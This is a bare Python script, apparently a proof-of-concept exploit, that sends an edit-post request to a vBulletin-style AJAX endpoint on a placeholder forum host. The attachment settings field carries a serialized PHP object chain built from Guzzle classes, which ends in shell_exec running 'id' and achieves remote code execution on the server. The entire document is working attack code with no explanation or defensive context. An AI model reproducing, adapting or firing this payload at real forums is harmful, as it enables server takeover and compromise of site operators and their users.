import requests
form = {
    'editPost': "1",
    'conversation[rawtext]': "[ATTACH=CONFIG]n1[/ATTACH]",
    'conversation[attachments][0][nodeid]': "1",
    'conversation[attachments][0][settings]': "a:2:{i:0;O:32:\"vB_Mail_Transport_PhpMailer_Smtp\":0:{}i:1;O:31:\"GuzzleHttp\\Cookie\\FileCookieJar\":4:{s:36:\"\u0000GuzzleHttp\\Cookie\\CookieJar\u0000cookies\";a:0:{}s:39:\"\u0000GuzzleHttp\\Cookie\\CookieJar\u0000strictMode\";b:0;s:41:\"\u0000GuzzleHttp\\Cookie\\FileCookieJar\u0000filename\";O:26:\"GuzzleHttp\\Psr7\\PumpStream\":5:{s:34:\"\u0000GuzzleHttp\\Psr7\\PumpStream\u0000source\";a:2:{i:0;O:23:\"GuzzleHttp\\HandlerStack\":3:{s:32:\"\u0000GuzzleHttp\\HandlerStack\u0000handler\";s:2:\"id\";s:30:\"\u0000GuzzleHttp\\HandlerStack\u0000stack\";a:3:{i:0;a:1:{i:0;s:8:\"constant\";}i:1;a:1:{i:0;s:13:\"base64_encode\";}i:2;a:1:{i:0;s:10:\"shell_exec\";}}s:31:\"\u0000GuzzleHttp\\HandlerStack\u0000cached\";N;}i:1;s:7:\"resolve\";}s:32:\"\u0000GuzzleHttp\\Psr7\\PumpStream\u0000size\";N;s:35:\"\u0000GuzzleHttp\\Psr7\\PumpStream\u0000tellPos\";i:0;s:36:\"\u0000GuzzleHttp\\Psr7\\PumpStream\u0000metadata\";N;s:34:\"\u0000GuzzleHttp\\Psr7\\PumpStream\u0000buffer\";O:28:\"GuzzleHttp\\Psr7\\BufferStream\":2:{s:33:\"\u0000GuzzleHttp\\Psr7\\BufferStream\u0000hwm\";i:16384;s:36:\"\u0000GuzzleHttp\\Psr7\\BufferStream\u0000buffer\";s:0:\"\";}}s:52:\"\u0000GuzzleHttp\\Cookie\\FileCookieJar\u0000storeSessionCookies\";b:0;}}",
}
requests.post("https://forum-alt.example.net/ajax/render/contententry_editor", data=form)
